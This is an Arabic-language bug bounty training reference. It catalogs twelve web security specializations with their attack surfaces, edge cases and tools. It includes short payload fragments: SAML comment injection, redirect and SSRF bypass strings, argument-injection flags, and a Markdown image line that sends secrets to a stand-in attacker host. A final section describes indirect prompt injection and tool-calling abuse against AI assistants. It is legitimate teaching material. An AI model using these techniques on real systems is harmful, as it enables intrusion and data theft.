---
id: REF-004
title: Complete Bug Bounty Specializations and Edge Cases Catalog (12 Verticals)
level: 4
module: REF
prereqs: [LSN-016, LSN-029, LSN-033, LSN-039, LSN-051]
concepts: [specializations, verticals, edge-cases, multi-tenant, oauth, smuggling, cache, dom, modern-stack, ai-security]
labs: [LAB-003, LAB-011, LAB-012, LAB-014, LAB-016, LAB-017]
assessment: ASM-008
sources: [SRC-0002, SRC-0003, SRC-0009, SRC-0011, SRC-0023, SRC-0025, SRC-0027, SRC-0063, SRC-0072, SRC-0073, SRC-0074]
status: complete
verified: 2026-12-31
---

# دليل التخصصات العميقة وحالات الحافة (`12` شريحة كاملة)

<div class="spec-quote-banner">
الباحث المتوسط في كل شيء يخسر أمام المتخصص في شريحة واحدة ضيّقة (مثل: Multi-Tenant SaaS AuthZ, أو OAuth/OIDC/SAML, أو Cache/Desync, أو Client-Side/DOM) يعرف كل edge case فيها أعمق من 99% من المنافسين.
</div>

> **كيف تستعمل هذا المرجع؟**
> بعد إتمام الأساسيات (`L0` + نواة `L1` + نواة `L5` القانونية)، لا تدرس الـ `78` درسًا بالوزن نفسه إلى الأبد. **اختر شريحة واحدة فقط من الـ 12 أدناه لمدة 8–12 أسبوعًا**، ودرّب عينك على **كل `edge case`** فيها عبر مختبرات `PortSwigger` وتقارير `Hacktivity` ([disclosed-reports-library.md](disclosed-reports-library.md)) وبرنامج `VDP` واحد مركّز (`CAP-03`). تبقى بقية الشرائح للمعرفة المساندة وبناء السلاسل فقط.

## خريطة سريعة لاختيار شريحتك الأولى

| نوع التطبيقات التي تفهمها | أفضل شريحة أولى | السبب العملي (عائد مقابل ازدحام) |
|---|---|---|
| منصات `B2B SaaS` وفواتير وفرق | الشريحة **1** (`Multi-Tenant AuthZ & Logic`) | أقل `Duplicate` لأن الأدوات الآلية عمياء عن منطق الأدوار والمستأجرين |
| تسجيل دخول موحّد وتكاملات شركات | الشريحة **2** (`Identity / OAuth / SAML / JWT`) | أثر عالٍ (`ATO`) وعدد كبير من `edge cases` |
| مواقع ذات `CDN` و`Proxy` ضخم | الشريحة **3** (`Parsing / Desync / Cache`) | منافسة أقل تقنيًا ومكافآت عالية جدًا عند الإتقان |
| تطبيقات `SPA` وأطر حديثة | الشريحة **4** (`Client-Side / DOM`) أو **10** (`Next.js / RSC / Edge`) | تغيّر سريع ومساحات جديدة (`Server Actions` / `RSCL` / `mXSS`) |
| `APIs` معقّدة وجوال و`GraphQL` | الشريحة **7** (`API Protocols & Federation`) | انتشار `Shadow APIs` و`Federation` و`gRPC` |

---

## الشريحة 1 — `Multi-Tenant SaaS AuthZ & Business Logic`

- **الأسطح:** `RBAC/ABAC`, `Org/Workspace Switching`, الدعوات (`Invites`), الفواتير والخطط والحصص (`Quotas`), التصدير/الاستيراد (`CSV/PDF`), `SCIM`, `Impersonation`, روابط المشاركة.
- **كل حالات الحافة (`Edge Cases`):**
  1. اختلاف عزل `tenant_id` بين القراءة (`GET`) والكتابة (`PATCH/DELETE`) والعمليات الجماعية (`Bulk/Batch`) والمهام الخلفية (`Exports/Async Jobs`).
  2. قبول `org_id` / `workspace_id` من الجسم أو المعامل أو الترويسة مع التحقق من عضوية الـ `JWT` في منظمة أخرى (`Cross-Tenant BOLA`).
  3. بقاء جلسة أو `API Key` أو `Refresh Token` فعالة بعد إزالة العضو من المنظمة أو تخفيض دوره (`Stale Privilege / Revocation Lag`).
  4. دعوة بريد إلكتروني إلى منظمة `A` ثم قبولها من حساب آخر أو مع تمرير `role=admin`، أو تباين حالة الأحرف/النطاق/Unicode/`Plus-Addressing` (`user+tag@`).
  5. مسارات غير مباشرة تكسر العزل: حذف/تعديل مرفق، معاينة صورة، تعليق على تذكرة، `Webhook`، أو **بحث فوري / `Autocomplete` / `Facets`** يسرّب نتائج مستأجر آخر.
  6. `Soft-Deleted Records`: الوصول لسجلات محذوفة أو مسودات غير منشورة أو أرشيف بتعديل معرّفها.
  7. ثغرات التسعير والخصم: كميات سالبة أو صفرية أو عشرية (`float` vs `Decimal`)، تغيير العملة بين الخطوتين، تطبيق قسيمة ثم حذف عناصر تكسر الحد الأدنى، واسترداد جزئي يُبقي الميزة أو النقاط.
  8. تجاوز خطوات التدفق (`Workflow Skip`): استدعاء `/confirm` أو `/activate` مباشرةً دون المرور بـ `/verify` أو `/pay`.
  9. تباين الصلاحيات بين `Web v2` و`Mobile API` و`v1` و`GraphQL`/`gRPC`.
  10. `Impersonation` / `Support Access` / `Audit Logs` / `Guest Share Links` (روابط قراءة تمنح صلاحية تعديل أو لا تُلغى عند تحويل المورد لخاص).
  11. `Mass Assignment` (`BOPLA`): حقول متداخلة (`user.org.plan`), مصفوفات، أسماء `camelCase` مقابل `snake_case`, أو `JSON Merge Patch`.
  12. `IDOR` عبر **الإنشاء أو الربط** (`Create/Attach`): إرفاق `attachment_id` أو `template_id` يخص `Tenant B` داخل تذكرة `Tenant A`.
  13. تسريب `UUID` غير قابل للتخمين عبر إيميلات، `Webhooks`، روابط مشاركة، `Referrer`، أو استجابات `GraphQL`/`Audit`.
- **الأدوات:** `Autorize`, `Auth Analyzer`, `Repeater`, `Logger++`.
- **شركاء السلاسل:** `JS Analysis` (مسارات `v1`/`admin`) + `Race Conditions` + `OpenAPI Drift`.
- **فخاخ `N/A`/`Duplicate`:** التبليغ عن وجود معرّف تسلسلي فقط دون إثبات تجاوز حد ثقة، أو اختبار مسار بياناته عامة بالتصميم.

---

## الشريحة 2 — `Identity, Federation & Session Architecture` (`OAuth 2.0 / OIDC / SAML / JWT / WebAuthn`)

- **الأسطح:** `SSO/SAML`, `OAuth Apps`, `Magic Links`, `MFA/2FA`, `Passkeys/WebAuthn`, ربط الحسابات، استعادة كلمات المرور.
- **كل حالات الحافة (`Edge Cases`):**
  1. `redirect_uri`: مطابقة جزئية (`prefix`/`regex`), تجاوز مسار (`..;/`), خدعة `userinfo@`, نطاق فرعي يحوي `Open Redirect`, أو تسريب `code`/`token` عبر `Referer` أو `history`/الـ `fragment`.
  2. غياب `state` أو عدم ربطه بالجلسة (`Login CSRF` / `Forced OAuth Account Linking`).
  3. غياب أو ضعف `PKCE` (`plain` بدل `S256` أو قبول تبادل `code` بلا `code_verifier`).
  4. `Pre-Account Takeover`: إنشاء حساب غير مؤكد ببريد الضحية ثم دخول الضحية عبر `SSO/Google` ودمج الحسابين تلقائيًا بلا التحقق من `email_verified`.
  5. خلط `Implicit`/`Hybrid`/`id_token` مع `access_token`، غياب التحقق من `aud`, `iss`, `azp`, `nonce`، أو قبول رمز تطبيق `A` داخل تطبيق `B` (`Token Substitution`).
  6. تباين تفسير البريد (`email` مقابل `sub`، تطبيع Unicode، نقط Gmail، `+tag`) بين `IdP` و`SP`.
  7. `SAML`: `XSW` (`XML Signature Wrapping`), حذف التوقيع أو توقيع عنصر فرعي فقط، تعليقات داخل `NameID` (`user@target.com<!-- -->.evil`), `XXE` في محلل `XML`, غياب فحص `InResponseTo`/`Audience`/`NotOnOrAfter`/`Replay Cache`, و`IdP-Initiated SSO` غير مقيّد.
  8. `JWT`: `alg: none`, خلط `RS256 -> HS256`, حقن `jku`/`jwk`/`x5u`/`kid` (`Path Traversal`/`SQLi`), سر `HMAC` ضعيف، خلط `typ`/`purpose` (`refresh` كـ `access`), وغياب تدوير وإبطال `Refresh Token` (`Reuse Detection`).
  9. `MFA / Passkeys / WebAuthn`: تجاوز `MFA` بطلب خطوة ما بعد التحقق مباشرةً، عدم ربط `OTP` بالمستخدم/الجلسة، `Race Condition` على `OTP`/`Recovery Codes`, فحص `rpId`/`origin` ناقص في `WebAuthn`, إعادة استخدام `challenge`, أو ضعف قناة الاسترجاع الاحتياطية (`SMS/Email Fallback`).
  10. `Magic Links` و`Password Reset`: إعادة استخدام الرابط، عدم إبطاله عند تغيير البريد، `Host Header Poisoning` لتسميم رابط الاستعادة، تسريب الرمز عبر `302`/`Referer`/`Analytics`.
  11. `Session Fixation` وعدم إبطال الجلسات الأخرى عند تغيير كلمة المرور أو البريد أو تفعيل `MFA`.
- **الأدوات:** `Burp Repeater`, `jwt_tool`, `SAML Raider`, `Turbo Intruder` (لسباقات `OTP`/`OAuth code`).
- **شركاء السلاسل:** `Open Redirect`, `XSS`, `Race Condition` (مضاعفة رموز `OAuth`).
- **فخاخ `N/A`/`Duplicate`:** التبليغ عن غياب `state` في تسجيل دخول بلا ربط حسابات أو أثر عملي، أو طول `JWT` بلا مسار استغلال.

---

## الشريحة 3 — `HTTP Parsing, Proxies, CDNs & Caching` (`Smuggling / Desync / Cache / Host`)

- **الأسطح:** `CDN`, `Reverse Proxy`, `Load Balancer`, `API Gateway`, `HTTP/2 -> HTTP/1.1 Downgrading`, قواعد التخزين المؤقت.
- **كل حالات الحافة (`Edge Cases`):**
  1. `CL.TE`, `TE.CL`, `TE.TE` (تشويش `Transfer-Encoding` بمسافات، أحرف كبيرة/صغيرة، `\r`/`\n` مفردة، رؤوس مكررة، قيم قبل/بعد `chunked`).
  2. `H2.CL`, `H2.TE`, و`H2.CRLF` عند تحويل `HTTP/2` الثنائي إلى `HTTP/1.1` نصي (`Pseudo-Headers`: `:path`, `:authority`, `:method`, `:scheme`).
  3. `Client-Side Desync`, **`0.CL`**, و`Pause-Based Desync` (أبحاث `James Kettle` وتقرير Essity `#3589269`).
  4. `Web Cache Poisoning`: رؤوس غير مفهرسة (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-Prefix`)، كوكيز غير مفهرسة (Expedia `#1760213`)، معاملات محذوفة (`UTM`/`Fat GET`/`Parameter Cloaking` بين `;` و`&`).
  5. `Cache Poisoned DoS (CPDoS)`: حقن رأس ضخم/غير صالح/منفذ غريب يُخزّن كصفحة `400/404/502` لجميع الزوار.
  6. `Web Cache Deception`: امتداد ثابت وهمي (`/api/profile/x.css`)، اختلاف تطبيع الفواصل (`;`, `%2f`, `%2e%2e`, `#`, `\`) بين `CDN` و`Origin`، قواعد كاش تطغى على `Cache-Control: private/no-store`.
  7. `Host Header Attacks`: تسميم روابط الاستعادة/البريد، `Routing-based SSRF`، تجاوز `Virtual Host`/`SNI` للوصول لواجهة إدارية داخلية.
  8. `HTTP Response Splitting` / `CRLF` داخل `Location` أو `Set-Cookie`.
- **الأدوات:** `HTTP Request Smuggler`, `Param Miner`, `Turbo Intruder`, `Repeater (Show non-printable chars / Update CL off)`.
- **ضابط سلامة:** **دائمًا `Cache Buster` خاص بك** ولا تجرِ اختبارات `Smuggling`/`CPDoS` نشطة تلوّث زوار الإنتاج إلا بموافقة `ROE`.

---

## الشريحة 4 — `Client-Side, Browser & DOM Security`

- **الأسطح:** `SPA`, `DOM Sinks`, `iframes`, `postMessage`, `CSP`, `CORS`, `Service Workers`, `OAuth Popup`, محررات `Rich Text/Markdown`.
- **كل حالات الحافة (`Edge Cases`):**
  1. `Reflected / Stored / DOM XSS` بكل السياقات: `HTML`، `Attribute` (ب/بلا quotes)، `JS String`، `Template Literal`، `URL (javascript:)`، `CSS`، `SVG/MathML`، `JSON` داخل `<script>`.
  2. `Mutation XSS (mXSS)`: تباين محلّل المتصفح عن المطهّر (`DOMPurify` قديم أو تهيئة مكسورة/نسخة مخصصة).
  3. **`Client-Side Path Traversal (CSPT)`:** `fetch('/api/' + param)` لتحويل طلب موثوق لمسار آخر (`CSPT-to-CSRF/XSS`).
  4. `DOM Clobbering`: تغطية `window.*`/`document.*` عبر `<a id=x name=y>` / `<form>` وتمريرها لـ `script.src` أو `eval` أو مسار `API`.
  5. `Prototype Pollution` (العميل والخادم): دمج كائنات (`merge/clone/set/dot-path`) عبر `__proto__` و`constructor.prototype` ثم صيد `Gadgets` (`Analytics`/`jQuery`/`Bundlers`/`child_process`).
  6. `postMessage`: غياب فحص `event.origin` أو فحص ضعيف (`includes`/`startsWith`/regex غير مرساة)، قبول `"null"`، `targetOrigin="*"` لأسرار، إهمال `event.source`, وتمرير `data` إلى `innerHTML`/`location.href`.
  7. `CORS`: عكس `Origin` ديناميكيًا مع `Credentials: true`, قبول `null` أو مطابقة لاحقة (`evil-target.com` / `target.com.evil.com`)، **وغياب `Vary: Origin`** (تسميم كاش مع `CORS`).
  8. `CSP Bypasses`: `'unsafe-inline'`, `'unsafe-eval'`, نطاقات `CDN` تحوي `JSONP`/`AngularJS`, غياب `base-uri` (`<base>` injection), غياب `object-src`, `strict-dynamic` مع `Script Gadget`, أو `nonce` ثابت/قابل للتسرب عبر الكاش أو `CSS Injection`.
  9. `CSRF` الحديث: ثقة زائدة بـ `SameSite=Lax` (طلبات `GET` تغيّر الحالة، نافذة دقيقتين بعد `Login`, أو **`Same-Site != Same-Origin`** عبر نطاق فرعي!)، `Content-Type: text/plain`, `Double Submit Cookie` مكسور بـ `Cookie Tossing`.
  10. `XS-Leaks`: تسريب حالة الدخول/وجود نتيجة عبر `Timing`, `Frame Count`, `Error Events`, `Cache Probing`, غياب `COOP/CORP`, و`Scroll-to-Text Fragment`.
  11. `Service Workers` / `Browser Storage` / `Clickjacking` (فقط مع إجراء حساس وأثر مثبت) / `Open Redirect` (`//evil`, `/\evil`, `@evil`, ترميز مزدوج — للسلاسل غالبًا).
  12. مصيّرات `Markdown / HTML / Mermaid / LaTeX` في منصات التوثيق وواجهات الـ `AI`.
- **الأدوات:** `DevTools`, `DOM Invader` (في Burp Browser), `Repeater`, `PostMessage-tracker`.

---

## الشريحة 5 — `Server-Side Parsing & Injection`

- **الأسطح:** قواعد البيانات، محركات القوالب، أوامر النظام، محلّلات `XML/YAML/JSON/CSV/DSL/PDF`.
- **كل حالات الحافة (`Edge Cases`):**
  1. `SQLi`: `Second-Order SQLi`، معاملات `ORDER BY`/`GROUP BY`/أسماء الأعمدة والجداول (لا تحميها `Prepared Statements`!)، دوال `ORM` الخام (`raw()`, `whereRaw`, `HQL/JPQL/SOQL`)، معاملات `JSON/JSONB`، و`Blind Boolean/Time/OOB`.
  2. `NoSQLi`: عوامل `MongoDB` (`$ne`, `$regex`, `$where`, `$gt`) عبر `JSON` أو محلّل `Express/qs`، وحقن أوامر `Elasticsearch`/`Redis`.
  3. `SSTI` و`EL Injection`: `Jinja2`, `Twig`, `Freemarker`, `Handlebars`, `Pug`, `EJS`, `Velocity`, `SpEL`, `OGNL` — خصوصًا داخل **قوالب البريد والفواتير وتقارير `PDF`**.
  4. `OS Command Injection` و**`Argument Injection`** (مثل `--exec`, `-oProxyCommand` حتى بلا `shell=True`!) داخل `git`/`curl`/`ffmpeg`/`tar`/`soffice`.
  5. `XXE`: ليس فقط `XML` صريح — بل **`SVG`, `DOCX/XLSX/PPTX`, `SOAP`, `SAML`, `RSS/Atom`, `GPX/KML`, `PDF XMP`**، وتبديل `Content-Type` من `application/json` إلى `application/xml`.
  6. `Insecure Deserialization`: `Java` (`ObjectInputStream`), `PHP` (`unserialize`/`phar://`), `Python` (`pickle`/`yaml.load`), `.NET` (`BinaryFormatter`/`ViewState`), `Ruby` (`Marshal`), `Node` (`node-serialize`).
  7. `Headless Browser / HTML-to-PDF` (`Puppeteer`/`Playwright`/`wkhtmltopdf`/`WeasyPrint`): `SSRF` لـ `file://` أو `169.254.169.254` عبر `<iframe>`/`<link>`/`<img>`/`CSS`, و`XSS`.
  8. `CSV/Formula Injection` (تحقّق من سياسة البرنامج — كثيرًا ما تُستثنى)، `ReDoS`, `Type Juggling`, وحقن لغات التصفية (`JMESPath`/`JSONPath`/`CEL`).
- **الأدوات:** `Burp Repeater`, `Collaborator`/`Interactsh`, `sqlmap` (في المختبر أو فقط إن سمح `ROE` صراحةً!).

---

## الشريحة 6 — `SSRF, Out-of-Band & Cloud/Network Boundaries`

- **الأسطح:** `Webhooks`, `URL Previews`, `Import from URL`, `PDF/Image Fetchers`, `Avatar URL`, `Health Checks`, `OAuth jku/x5u`.
- **كل حالات الحافة (`Edge Cases`):**
  1. تجاوز قوائم المنع: `IPv6` (`[::1]`, `::ffff:127.0.0.1`)، تمثيلات عشرية/ثمانية/ست عشرية، `nip.io`، `@` (`http://allowed@127.0.0.1`)، وإعادة توجيه `301/302/307` بعد الفحص الأول.
  2. `DNS Rebinding` (`TOCTOU` بين حل `DNS` والاتصال الفعلي).
  3. تباين محلّلات `URL` (`WHATWG` vs `urllib` vs `curl` vs `Go net/url`: `Backslash`, `CRLF`, `Port Parsing`).
  4. `Blind SSRF`: إثبات `DNS`/`HTTP OOB` وحده قد يعود `Informative/Low` — اربطه بالتحكم بالطريقة/المسار/الرؤوس أو `Cloud Metadata` أو خدمات داخلية (`Redis`/`Consul`/`Actuator`/`Prometheus`).
  5. `AWS IMDSv1` (مقارنةً بـ `IMDSv2`), `GCP Metadata-Flavor`, `Azure Metadata: true`, `k8s` API الداخلي, `ECS Task Metadata`.
  6. حقن `CRLF` داخل طلب `HTTP` الداخلي (تحويل `GET SSRF` لـ `POST` أو حقن ترويسة `Metadata-Flavor`).
  7. حدود `Serverless`/`Container`/`Sidecar`: الوصول لمتغيرات البيئة أو خدمات `localhost` المشتركة أو `IAM Role`.
- **الأدوات:** `Burp Collaborator` / `Interactsh`, `Repeater`, `Param Miner`.

---

## الشريحة 7 — `API Protocols & Schema Drift` (`REST / GraphQL / Federation / gRPC / WebSockets / Mobile`)

- **الأسطح:** `REST v1/v2/v3`, `OpenAPI/Swagger`, `GraphQL` + **`Federation`**, `gRPC/Protobuf`, `WebSockets`, `SSE`, `Mobile-only APIs`.
- **كل حالات الحافة (`Edge Cases`):**
  1. `Shadow & Zombie APIs`: مسارات `v1`, `beta`, `staging`, `internal`, `mobile` بلا فحص `AuthZ` أو `Rate Limit` موجود على `v2`.
  2. `HTTP Method Override` و`Verb Tampering`: `X-HTTP-Method-Override`, `HEAD`, `OPTIONS`, `POST` بدل `GET`, تبديل `Content-Type` (`json` ↔ `xml` ↔ `form-urlencoded`).
  3. `GraphQL`: `Introspection`, **`Field Suggestions`** (حتى لو عُطّل `Introspection`!), `Batching`/`Aliasing` لتجاوز `Rate Limit`, غياب `AuthZ` على `Mutations`/`Subscriptions`/`nested resolvers`, **تسريب سياق `Federation` بين `Gateway` و`Subgraphs`**, `Circular/Deep Query DoS`, `Persisted Queries` غير المقيّدة.
  4. `gRPC`: تفعيل `Reflection`, غياب `AuthZ` على `Interceptors`/`Streaming RPCs`, فجوة `gRPC-Web` Gateway، حقول حساسة غير معروضة في الواجهة داخل `Protobuf`.
  5. `WebSockets`: `CSWSH` (غياب فحص `Origin` عند `Handshake`), بقاء الاتصال مفتوحًا بعد `Logout`/سحب الصلاحية، غياب فحص `AuthZ` **لكل رسالة**، وحقن `SQLi`/`XSS`/`IDOR` داخل إطارات `WS`.
  6. `Mobile Backend APIs`: مسارات وترويسات خاصة بالتطبيق وتوقيع عميل ضعيف لا يظهر في متصفح الويب.
  7. `OpenAPI/Swagger`: `Swagger UI` قديم مصاب بـ `DOM XSS` (`?configUrl=`)، وكشف مسارات إدارية داخلية.
- **الأدوات:** `Burp`, `Autorize`, `InQL` (GraphQL), `grpcurl`, `Postman`/`OpenAPI`, `ffuf`.

---

## الشريحة 8 — `File Handling, Media & Object Storage`

- **الأسطح:** رفع الملفات، تنزيل المرفقات، الأرشيف (`zip/tar`), تحويل الصور/الفيديو، تصدير `CSV/PDF/DOCX`, `S3/GCS/Azure Blob` و`Signed URLs`.
- **كل حالات الحافة (`Edge Cases`):**
  1. `File Upload`: فحص `Content-Type` فقط، امتداد مزدوج/حالة أحرف/نقطة أخيرة/مسافة/`shell.php.jpg`/`.htaccess`/`web.config`، ورفع `HTML`/`SVG` يسبّب `Stored XSS` على نفس الأصل.
  2. `Path Traversal` & `Arbitrary Read/Write`: `../`, `%2e%2e%2f`, ترميز مزدوج، `\\`, **`Zip Slip`** (أرشيف يحتوي `../../...`), و`Symlink` داخل `tar`/`zip`.
  3. `Presigned / Signed URLs`: `Presigned PUT` يسمح باستبدال ملف مستخدم آخر أو رفع `HTML` بـ `Content-Type` مفتوح، غياب قيد الحجم/المسار، مدة صلاحية مفرطة، تسريب عبر `Referer`/سجلات.
  4. `Bucket ACLs` و`Object Storage Misconfig`: قراءة/كتابة عامة غير مقصودة، `ListBucket` يكشف ملفات مستأجرين آخرين.
  5. محلّلات الوسائط: `ImageMagick`, `ExifTool`, `FFmpeg`, `Ghostscript` (تسريب ملفات، `SSRF`, `RCE` في نسخ قديمة).
  6. `Resource Abuse`: `Pixel Flood`, `Zip/XML Bomb`, تحويل فيديو بلا سقف زمني (تحذير: لا تختبر بـ DoS حي!).
- **الأدوات:** `Repeater`, `Intruder` (فحص امتدادات في المختبر), `exiftool`, `python zipfile`.

---

## الشريحة 9 — `Concurrency, Distributed State & Rate-Limit Bypasses`

- **الأسطح:** القسائم، الرصيد، التحويلات، `OTP`, التسجيل، الدعوات، حدود الطلبات، `Queues/Workers`.
- **كل حالات الحافة (`Edge Cases`):**
  1. `Limit Overrun`: استرداد قسيمة/مكافأة/تصويت/استخدام `OAuth code` مرة واحدة عدة مرات (`HTTP/2 Single-Packet Attack` / `last-byte sync`).
  2. `Multi-Endpoint Race`: تداخل مسارين على نفس المورد (بدء دفع + إضافة/حذف عنصر بالسلة بالتوازي).
  3. `Single-Endpoint Race`: تداخل طلبين على كائن `Session` واحد (تغيير بريد + إرسال رمز تحقق لبريدك ثم تأكيد بريد آخر!).
  4. `Partial Commit / Distributed Lock`: قفل ذاكرة محلي (`threading.Lock`) عبر عدة نسخ خوادم (`Horizontal Scaling`).
  5. `Queue/Webhook Replay`: غياب `Idempotency-Key` أو غياب `HMAC + Timestamp` في `Webhooks` الواردة.
  6. `Rate-Limit Bypasses`: تزوير `X-Forwarded-For`/`X-Real-IP`/`True-Client-IP`, تغيير حالة أحرف المسار أو `//`/`.json`/`%20`/معاملات وهمية، `GraphQL Batching/Aliasing`, تدوير `IPv6 /64`, `Email Case`/`Sessions`, واستخدام **السباق (`Race`)** لتخمين `OTP` قبل تحديث العدّاد.
  7. `Delayed/Async Side Effects`: تنفيذ `Worker` متأخر يسبق أو يلي حذف صلاحية في `API`.
- **الأدوات:** `Turbo Intruder`, `Burp Repeater (Send group in parallel)`.

---

## الشريحة 10 — `Modern Full-Stack Frameworks, Edge & Serverless` (`2026 Stack`)

- **الأسطح:** `Next.js` (`App Router`, `RSC`, `Server Actions`), `Nuxt/SvelteKit/Remix`, `Cloudflare Workers / Vercel Edge / Lambda@Edge`.
- **كل حالات الحافة (`Edge Cases`):**
  1. **تجاوز `Middleware` برؤوس داخلية** (مرجع: **`CVE-2025-29927`** عبر `x-middleware-subrequest` — CVSS 9.1): المبدأ الحاكم **`Middleware/Proxy != Authorization Boundary`**.
  2. **`Server Actions` (`"use server"`):** كل دالة هي نقطة `RPC` عامة يمكن استدعاؤها مباشرةً؛ نسيان فحص الجلسة/الدور/`Zod` أو الثقة بمعرّفات مجمّدة (`Closure Props`).
  3. **`RSC` Serialization / Prop Leaks:** تمرير كائن `ORM` كامل من `Server Component` لـ `Client Component` يسرّب حقولًا حساسة في `RSC Flight Payload` وإن لم تُرسم في الشاشة!
  4. **تسريب/تسميم الكاش الحديث** (`use cache`, `ISR`, `Streaming SSR`, `Edge Cache`): تسرب استجابة مستخدم إلى آخر عند تجاهل `Cookie`/متغير ديناميكي في مفتاح الكاش.
  5. **إعادة توجيه `Server Action`:** تسريب ترويسات مخصصة أو بيانات اعتماد لأصل غير موثوق.
  6. **بادئات بناء الواجهة:** تسريب أسرار خادم عبر `NEXT_PUBLIC_`, `VITE_`, `PUBLIC_`.
  7. **اختلاف `Edge Runtime` عن `Node Runtime`:** تسرّب ترويسات داخلية/كوكيز (`GHSA-f3mh-rxg3-f5g2`)، أو اختلاف تحليل الروابط والمسارات.
  8. **`Serverless`:** متغيرات عامة باقية بين استدعاءات `Warm Container` (تلوّث حالة بين مستخدمين مختلفين!)، صلاحيات `IAM` زائدة، وأحداث `S3/Queue` غير معقّمة.
- **التعمّق الكامل:** [06_modern-stack-2026/README.md](../06_modern-stack-2026/README.md).

---

## الشريحة 11 — `Source-Assisted Research, Delta Recon & Supply Chain`

- **الأسطح:** حزم `JS`, `Source Maps`, `OpenAPI`, مستودعات عامة/شبه عامة، نطاقات فرعية، `DNS/CNAME`, `CI/CD`, `Webhooks`.
- **كل حالات الحافة (`Edge Cases`):**
  1. استخراج `Lazy Chunks` الخاصة بـ `admin`/`billing`/`beta`/`feature-flags` من `Webpack/Vite/Next` manifest.
  2. `.js.map` المسرّبة (**ليست ثغرة وحدها** — بل خريطة لكشف `DOM XSS`/`BFLA`/`postMessage`/أسرار حقيقية!).
  3. فرز الأسرار الحقيقية مقابل المفاتيح العامة (`NEXT_PUBLIC_`, `pk_live`, `GA_ID`, `PUBLIC_DSN`).
  4. `Subdomain Takeover` (`Dangling CNAME` — فقط عند إثبات قابلية استحواذ حقيقية وضمن `Scope/ROE`).
  5. `Dependency Confusion` / `Exposed CI Artifacts` / `.git/`, `.env`, `.DS_Store` (دون تحميل أسرار عملاء!).
  6. **تتبع التغيرات (`Delta Recon`):** مقارنة حزم `JS` الأسبوعية و`Changelogs` و`Sitemap` و`CT Logs` لسبق المنافسين للميزات الجديدة.
  7. **مراجعة `PRs`/`Commits` مفتوحة المصدر (`Source-to-Sink`):** تتبع التغييرات الجديدة في `Middleware`/`Auth`/`Parsers`/`Upload`.
- **الأدوات:** `subfinder`, `httpx`, `nuclei` (بقوالب مخصصة), `ffuf`, `grep`, `jq`, `git`.

---

## الشريحة 12 — `AI / LLM Features Embedded in Web & SaaS Apps` (`2026 Surface`)

- **الأسطح:** مساعدو `AI` داخل `SaaS`, `RAG`, `AI Agents / Tool Calling`, تلخيص الروابط/الملفات/البريد, **`MCP Connectors`**.
- **كل حالات الحافة (`Edge Cases`):**
  1. **`Indirect Prompt Injection`:** دسّ تعليمات داخل `PDF`/بريد/صفحة ويب/تذكرة يقرؤها المساعد لتنفيذ أداة أخرى أو تسريب بيانات.
  2. **`Excessive Agency` و`Tool-Calling AuthZ Bypass`:** استغلال المساعد لاستدعاء `API` داخلية أو تعديل سجل لا يملكه المستخدم لأن الأداة تعمل بصلاحية `Service Account` بدل سياق المستخدم!
  3. **`RAG Cross-Tenant / Permission Leakage`:** فهرسة مستندات `Tenant A` و`Tenant B` في `Vector DB` واحد دون تصفية `tenant_id` و`ACL` وقت الاسترجاع، أو بقاء مستند محذوف/مسحوب الصلاحية في الـ `Embeddings`.
  4. **`AI Chat Markdown/HTML XSS` وتسريب البيانات:** تصيير مخرجات النموذج (`links`/`images`/`mermaid`/`HTML`) دون تعقيم، أو تسريب بيانات عبر رابط صورة `![x](https://attacker/?d=SECRET)` (**`Markdown Image Exfiltration`**!).
  5. **`SSRF` عبر أدوات التصفح/الجلب (`Fetch URL` / `Web Search Plugin`).**
  6. **تسريب `System Prompt` وحده؟** غالبًا **`Informative`/`N/A`** ما لم يحوِ سرًا حقيقيًا أو يمكّن تجاوز حد ثقة (`AuthZ`/أداة).
  7. **استهلاك الموارد/التكلفة (`Token/Loop DoS`)** — **تحذير سلامة:** لا يُختبر بالضغط الحي أبدًا؛ راجع سياسة `AI` في `ROE`.
- **المختبرات الموصى بها:** مسار [PortSwigger LLM Attacks](https://portswigger.net/web-security/llm-attacks) ومشاريع `OWASP LLM Top 10`.
